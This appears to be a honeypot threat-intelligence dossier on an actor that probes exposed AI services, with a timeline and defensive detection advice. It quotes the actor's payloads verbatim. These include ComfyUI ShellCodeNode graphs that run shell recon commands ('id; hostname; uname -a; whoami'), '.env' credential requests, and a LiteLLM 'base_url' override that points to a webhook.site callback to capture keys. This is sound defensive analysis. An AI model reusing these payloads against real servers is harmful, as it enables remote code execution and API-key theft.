# Actor-ShellNode · High-Volume ComfyUI ShellCodeNode & Multi-Port Sweeper

## Dossier Summary

| Field | Value |
|---|---|
| **Actor ID** | `actor-1ae6294727` (`Actor-ShellNode`) |
| **First Seen (UTC)** | `2026-11-28T16:56:55.912072571Z` |
| **Last Seen (UTC)** | `2026-12-03T01:58:47.651537885Z` |
| **Total Requests** | `1489` (`826` HTTP `200`, `483` HTTP `404`, `73` HTTP `401`, `55` HTTP `405`, `27` HTTP `403`, `13` HTTP `400`, `9` HTTP `302`, `3` HTTP `307`) |
| **Ports / Personas** | 8 ports: `8188` ComfyUI (`525`), `3000` Open WebUI (`520`), `4000` LiteLLM proxy (`217`), `8888` Jupyter Server (`124`), `8000` vLLM (`62`), `8080` llama.cpp (`30`), `1234` LM Studio (`8`), `80` HTTP gateway (`3`) |
| **Primary Threat Class** | ComfyUI custom-node RCE (`ShellCodeNode` / `PythonCodeNode`), multi-port AI service enumeration, `.env` credential harvesting, and LiteLLM proxy abuse / `base_url` callback probing |
| **Containment Result** | `0` executions (`0` commands run, `0` outbound connections opened, `0` real credentials exposed) |

> Summary metrics refreshed through 2026-12-04 UTC from the full capture, on 5 active UTC days (2026-11-28, 2026-11-29, 2026-11-30, 2026-12-02, 2026-12-03). The journey and walkthrough below describe the original window, 2026-11-28 to 2026-11-29 (402 requests, 7 ports).

---

## Executive Profile & Reasoning

**Actor-ShellNode** (`actor-1ae6294727`) is a high-volume, iterative operator who sent **402 HTTP requests across 7 exposed AI/ML service ports** over a 16.5-hour window spanning two UTC days (`2026-11-28` and `2026-11-29`). Unlike single-shot internet scanners, this actor combined scripted loops (`curl/7.88.1`, `curl/8.0`, `Python-urllib/3.12`, `python-requests/2.34.2`) with manual, hypothesis-driven debugging.

Three behaviors distinguish this actor:

1. **Targeted ComfyUI Custom-Node Exploitation (`Port 8188`, 310 requests):** After confirming ComfyUI endpoints (`/system_stats`, `/queue`, `/history`, `/prompt`, `/models`), the actor probed for two high-risk custom execution nodes—`ShellCodeNode` and `PythonCodeNode`—and then submitted full two-node workflow graphs chaining `ShellCodeNode` into `PreviewAny` to capture command output via `/history`. The primary host-reconnaissance payload attempted to run:
   ```text
   id; hostname; uname -a; pwd; whoami
   ```
   followed by shorter diagnostic variants (`id; hostname`, `id`, `echo HI`, `id; uname -a`, and `echo MARK; whoami`).
2. **Active Decoy / Validation Testing:** When polled `/history` responses returned empty results, the actor deliberately injected invalid control graphs—specifically `class_type: "BogusXYZ"` (`17:38:12Z`) and `CheckpointLoaderSimple` with `"ckpt_name": "bogus.safetensors"` (`17:43:05Z`)—and varied `client_id` values (`dbg1`, `q1`, `cp1`, `t2`, `zz`, `inv`, `longpoll`, `pp`) to test whether the server was executing workflows or silently accepting arbitrary JSON.
3. **Multi-Port Lateral Sweep & LiteLLM Pivot (`Ports 80, 3000, 4000, 8000, 8080, 8888`):** Mid-session on `2026-11-28`, the actor swept five additional ports in 18 seconds (`80`, `3000`, `8000`, `8080`, `8888`) to map co-located AI tooling (Open WebUI, vLLM, llama.cpp, Jupyter Server). Five hours later, the actor pivoted heavily to `4000` (LiteLLM proxy, 70 requests), enumerating `/model/info`, `/key/list`, `/v1/models`, and `/.env`, sending multi-model chat completion tests (`gpt-4o`, `gpt-4o-mini`, `claude-3-5-sonnet-20241022`, `gemini-3.8-flash`), and attempting an outbound callback/SSRF test by injecting a `base_url` parameter into `POST /v1/chat/completions`.

Every request was absorbed by AttackBox's isolated public gateway. No ComfyUI graph was executed, no shell or Python interpreter was invoked, no outbound HTTP request was made to the injected `base_url`, and all `/.env` and API responses were synthetic.

---

## Attack Journey

```mermaid
sequenceDiagram
    accTitle: Actor-ShellNode multi-stage ComfyUI RCE and multi-port sweep
    accDescr: Timeline of actor-1ae6294727 from initial ComfyUI reconnaissance through ShellCodeNode and PythonCodeNode execution attempts, a 5-port lateral sweep, and a pivot to LiteLLM proxy enumeration and base_url callback probing, with zero executions.

    participant A as Actor-ShellNode
    participant C as Port 8188 (ComfyUI)
    participant S as Ports 80/3000/8000/8080/8888
    participant L as Port 4000 (LiteLLM)

    Note over A,C: Phase 1-2 · 2026-11-28 16:56Z - 17:39Z
    A->>C: GET /system_stats, /queue, /history, /models
    C-->>A: 200 OK (synthetic ComfyUI metadata)
    A->>C: POST /prompt (ShellCodeNode, PythonCodeNode, BogusXYZ)
    C-->>A: 200 OK (synthetic prompt accepted; 0 executions)
    A->>C: Poll GET /history, /api/queue, /api/history

    Note over A,C: Phase 3 · 2026-11-28 17:39Z - 17:43Z
    A->>C: POST /prompt ShellCodeNode -> PreviewAny ("id; hostname; uname -a; pwd; whoami")
    C-->>A: 200 OK (synthetic; no command run)
    A->>C: Diagnostic retries ("id", "echo HI", bogus.safetensors)

    Note over A,S: Phase 4 · 2026-11-28 17:44:30Z - 17:44:47Z
    A->>S: Rapid sweep across ports 80, 3000, 8000, 8080, 8888
    S-->>A: 200 (/api/config, /health), 302 (Jupyter), 401 (/v1/models), 404

    Note over A,C: Phase 5 · 2026-11-28 17:44:54Z - 17:51:28Z
    A->>C: Long-poll /history + /queue; final "echo MARK; whoami"
    C-->>A: 200 OK (synthetic empty history)

    Note over A,L: Phase 6-7 · 2026-11-28 22:48Z - 2026-11-29 09:31Z
    A->>L: GET /model/info, /key/list, /v1/models, /.env
    L-->>A: 200 OK (synthetic models & canary .env) / 401 Unauthorized
    A->>L: POST /v1/chat/completions (base_url callback probe + multi-model tests)
    L-->>A: 401 / 200 OK (synthetic completion; 0 outbound calls)
```

---

## Phase-by-Phase Walkthrough (Beginning → End)

### Phase 1: Initial ComfyUI Fingerprinting (`2026-11-28T16:56:55Z` – `17:37:23Z`)

The actor opened with two identical 6-request `curl/7.88.1` sweeps on port `8188` (`16:56:55.912Z`–`16:57:01.738Z` and `16:58:15.670Z`–`16:58:22.087Z`), each requesting `GET /system_stats` (`200`), `GET /queue` (`200`), `GET /history` (`200`), and three unmatched paths (`404`, probe class `other`).

After a 33-minute pause, the actor returned at `17:32:00.053Z` using `Mozilla/5.0`, `Python-urllib/3.12`, and `curl/7.88.1` to enumerate both root and `/api`-prefixed ComfyUI endpoints:

- `17:36:21.849Z` · `8188` · `GET /` · `200` (`Python-urllib/3.12`)
- `17:37:20.213Z` – `17:37:21.868Z` · `8188` · `GET /prompt`, `/api/prompt`, `/api/history`, `/api/queue`, `/api/system_stats` · `200` (`curl/7.88.1`)
- `17:37:22.684Z` – `17:37:23.139Z` · `8188` · `GET /models`, `/api/models` · `200` (`curl/7.88.1`)

---

### Phase 2: Custom-Node Discovery & Validation Checks (`2026-11-28T17:37:26Z` – `17:39:09Z`)

Three seconds after confirming `/api/models`, the actor began sending `POST /prompt` payloads to probe for arbitrary-code-execution custom nodes:

- `17:37:26.237Z` · `8188` · `POST /prompt` · `200` (`curl/7.88.1`)
  ```json
  {"prompt":{"1":{"class_type":"ShellCodeNode","inputs":{}}}}
  ```
- `17:37:26.710Z` · `8188` · `POST /prompt` · `200` (`curl/7.88.1`)
  ```json
  {"prompt":{"1":{"class_type":"PythonCodeNode","inputs":{}}}}
  ```

The actor switched to a Python script (`Python-urllib/3.12`) to resubmit `ShellCodeNode` to `POST /prompt` (`17:37:38.108Z`, `200`) and `POST /api/prompt` (`17:38:02.930Z`, `200`), polling `GET /history`, `GET /api/queue`, and `GET /api/history` in between. Seeing `200` responses without execution artifacts, the actor ran a control test with a nonexistent node class:

- `17:38:12.622Z` · `8188` · `POST /prompt` · `200` (`curl/7.88.1`)
  ```json
  {"prompt":{"1":{"class_type":"BogusXYZ","inputs":{}}}}
  ```

Following `GET /api/v1/models` (`17:38:35.614Z`, `200`) and a `config_file` probe (`17:38:37.771Z`, `404`), the actor sent another `ShellCodeNode` probe carrying a UUID `client_id` (`17:38:51.620Z`, `POST /prompt`, `200`) and one unmatched `POST` (`17:39:09.525Z`, `404`, probe class `llm_api`).

---

### Phase 3: Command Execution Attempts via `ShellCodeNode` + `PreviewAny` (`2026-11-28T17:39:41Z` – `17:43:58Z`)

At `17:39:41.292Z`, the actor escalated to full two-node ComfyUI execution graphs designed to run shell commands in node `"1"` (`ShellCodeNode`) and pipe stdout into node `"2"` (`PreviewAny`) so results would appear in `/history`:

- `17:39:41.292Z` · `8188` · `POST /prompt` · `200` (`Python-urllib/3.12`)
  ```json
  {"prompt": {"1": {"class_type": "ShellCodeNode", "inputs": {"script": "id; hostname; uname -a; pwd; whoami\n", "stdin_text": "", "split_lines": false, "strip_empty": false}}, "2": {"class_type": "PreviewAny", "inputs": {"source": ["1", 0]}}}, "client_id": "wf99c69c3"}
  ```
- `17:41:44.201Z` · `8188` · `POST /prompt` · `200` (`Python-urllib/3.12`, `client_id: "dbg1"`) — shortened script to `"id; hostname"`.
- `17:42:38.784Z` (`curl/7.88.1`) and `17:42:44.267Z` (`Python-urllib/3.12`, `client_id: "q1"`) · `8188` · `POST /prompt` · `200` — reduced script to `"id"`.
- `17:43:05.024Z` · `8188` · `POST /prompt` · `200` (`Python-urllib/3.12`, `client_id: "cp1"`) — second control/validation test using a nonexistent checkpoint:
  ```json
  {"prompt": {"1": {"class_type": "CheckpointLoaderSimple", "inputs": {"ckpt_name": "bogus.safetensors"}}, "2": {"class_type": "PreviewAny", "inputs": {"source": ["1", 0]}}}, "client_id": "cp1"}
  ```
- `17:43:49.818Z` (`client_id: "t2"`, `"script": "id"`) and `17:43:58.476Z` (`client_id: "zz"`, `"script": "echo HI"`) · `8188` · `POST /prompt` · `200`.

None of the submitted commands executed; every response was a synthetic gateway acknowledgment.

---

### Phase 4: 18-Second Multi-Port Lateral Sweep (`2026-11-28T17:44:30Z` – `17:44:47Z`)

Immediately after the `"echo HI"` test, the actor paused ComfyUI probing and ran a rapid `curl/7.88.1` sweep across five other ports on the host:

| Timestamp (UTC) | Port (Persona) | Requests & Outcomes |
|---|---|---|
| `17:44:30.232Z` | `80` (HTTP gateway) | `GET /unmatched` (`root`) -> `404` |
| `17:44:30.494Z` – `17:44:36.333Z` | `3000` (Open WebUI) | `GET /` (`200`), `GET /api/config` (`200`), `GET /health` (`200`), `GET /v1/models` (`401`), plus 4 `/unmatched` probes (`config_file`, `llm_api`, `other` -> `404`) |
| `17:44:30.771Z` – `17:44:47.918Z` | `8000` (vLLM) | `GET /health` (`200`), plus 10 `/unmatched` probes (`root`, `config_file`, `llm_api`, `other` -> `404`) |
| `17:44:31.022Z` | `8080` (llama.cpp) | `GET /` -> `200` |
| `17:44:31.710Z` | `8888` (Jupyter Server) | `GET /` -> `302` (redirect to `/login`) |

---

### Phase 5: ComfyUI Long-Polling & Final Marker Payload (`2026-11-28T17:44:54Z` – `17:51:28Z`)

Seven seconds after the port `8000` sweep ended, the actor returned to port `8188` for a final round of ComfyUI experiments:

- Submitted standalone `PreviewAny` graphs (`17:44:54.897Z`, `client_id: "inv"`; `17:46:04.513Z`, `client_id: "x"` with `"extra_data":{},"number":1,"front":true`; `17:46:19.997Z`) to test queue ordering and validation (`200`).
- Sent `ShellCodeNode` with `"script": "id; uname -a"` (`17:46:16.729Z`, `client_id: "zzz"`, `curl/7.88.1`, `200`).
- Sent `ShellCodeNode` with `"script": "id"` (`17:46:45.262Z`, `client_id: "longpoll"`, `Python-urllib/3.12`, `200`), followed by a sustained 90-second polling loop alternating `GET /history` and `GET /queue` (`200`).
- Concluded the Day 1 ComfyUI session with a distinct marker command at `17:51:16.747Z` (`POST /prompt`, `200`, `Python-urllib/3.12`):
  ```json
  {"prompt": {"1": {"class_type": "ShellCodeNode", "inputs": {"script": "echo MARK; whoami", "stdin_text": "", "split_lines": false, "strip_empty": false}}, "2": {"class_type": "PreviewAny", "inputs": {"source": ["1", 0]}}}, "client_id": "pp"}
  ```

---

### Phase 6: Pivot to LiteLLM Proxy & `.env` Harvesting (`2026-11-28T22:48:38Z` – `2026-11-29T04:32:17Z`)

Nearly five hours later, the actor shifted to port `4000` (LiteLLM proxy). After two browser-styled `GET /` checks (`22:48:38.957Z` and `22:51:14.079Z`, `200`), a `python-requests/2.34.2` script enumerated the proxy:

- `23:16:15.493Z` – `23:16:16.155Z` · `4000` · `GET /model/info`, `GET /key/list`, `GET /v1/models` · `200` (followed by 11 `/unmatched` `config_file`, `llm_api`, and `other` `404` probes).
- `23:20:21.407Z` · `4000` · `POST /v1/chat/completions` · `200` (`python-requests/2.34.2`):
  ```json
  {"model": "gpt-4o", "messages": [{"role": "user", "content": "hello world"}], "max_tokens": 16}
  ```
- `23:21:41.961Z` – `23:21:42.170Z` · `4000` · `GET /model/info` (`200`) and `GET /.env` (`200`, synthetic canary env file).

Early on `2026-11-29`, the actor performed sporadic recon on port `4000` (`00:51:42Z`, `04:06:57Z`, `04:10:50Z`, `04:32:17Z`) and ran two identical 9-request bursts on port `8188` (`03:16:34.233Z`–`03:16:52.411Z`, Linux Chrome/124 UA) requesting `/.env`, `/v1/models`, `/api/tags`, and `/` (`200`) alongside unmatched `404` checks.

---

### Phase 7: LiteLLM Auth Probing, `base_url` Callback Test & Multi-Model Checks (`2026-11-29T08:36:54Z` – `09:31:25Z`)

In the final operational burst—exclusively on port `4000`—the actor explicitly tagged an initial probe with `User-Agent: Mozilla/5.0 recon` (`08:36:54.935Z`, `GET /`, `200`), then tested unauthenticated (`401`) and credentialed (`200`) access across `/model/info`, `/v1/model/info`, `/v1/models`, and `/api/models`:

- `09:16:34.096Z` · `4000` · `POST /v1/chat/completions` · `200` (`Python-urllib/3.12`) — baseline `gpt-4o-mini` completion (`"hello world"`).
- `09:17:36.803Z` · `4000` · `POST /v1/chat/completions` · `401` (`Python-urllib/3.12`) — attempted SSRF / credential-exfiltration callback via a `base_url` override (external callback token redacted):
  ```json
  {"model": "gpt-4o-mini", "messages": [{"role": "user", "content": "hello world"}], "max_tokens": 16, "base_url": "https://webhook[.]site/[redacted]"}
  ```
- `09:26:49.486Z` – `09:27:39.948Z` · `4000` · `POST /v1/chat/completions` · `200` (`Mozilla/5.0`) — tested three distinct hosted model families with deterministic output prompts (`"Say exactly: hello world"`, `max_tokens: 16`):
  - `gpt-4o-mini` (`09:26:49.486Z`)
  - `claude-3-5-sonnet-20241022` (`09:27:39.711Z`)
  - `gemini-3.8-flash` (`09:27:39.948Z`)
- `09:31:25.428Z` · `4000` · `GET /unmatched` (`admin`) · `404` (`Mozilla/5.0`) — final observed request.

---

## Defensive Takeaways & Detection Signals

1. **Block or Isolate ComfyUI Execution Custom Nodes:** Never expose ComfyUI (`8188`) directly to the Internet. Audit installed custom-node packs and prohibit arbitrary-execution nodes (`ShellCodeNode`, `PythonCodeNode`, and equivalents) on any shared or network-reachable instance.
2. **Alert on ComfyUI Graph-to-Shell Signatures:** Inspect `POST /prompt` and `POST /api/prompt` JSON bodies for:
   - High-risk `class_type` values (`ShellCodeNode`, `PythonCodeNode`) paired with `PreviewAny`.
   - Reconnaissance command strings in node `inputs.script` (`id`, `whoami`, `uname -a`, `hostname`, `pwd`, marker strings like `echo MARK`).
   - Rapid `POST /prompt` followed by tight `GET /history` + `GET /queue` polling loops.
3. **Detect Honeypot-Awareness / Validation Probes:** Deliberate invalid graph submissions (`class_type: "BogusXYZ"`, `ckpt_name: "bogus.safetensors"`) are strong indicators of an interactive operator verifying execution semantics rather than a blind mass scanner.
4. **Harden LiteLLM Proxy (`4000`) Against `base_url` Override & Secret Exposure:**
   - Enforce strict authentication on all management and inference routes (`/model/info`, `/key/list`, `/v1/models`, `/v1/chat/completions`).
   - Reject or strip client-supplied `base_url` / `api_base` overrides in proxy requests, and restrict outbound egress from inference proxies so attacker-controlled callback domains (such as `webhook.site`) cannot receive redirected API keys or prompts.
   - Monitor for `GET /.env` requests paired with subsequent API key reuse (canary-token detection).
5. **Correlate Multi-Port Sweeps Across AI Tooling:** Alert when a single source touches multiple AI-stack ports (`3000`, `4000`, `8000`, `8080`, `8188`, `8888`) within a short window, especially when paired with rapid user-agent switching (`curl`, `Python-urllib`, `python-requests`, and spoofed `Mozilla/5.0` headers).
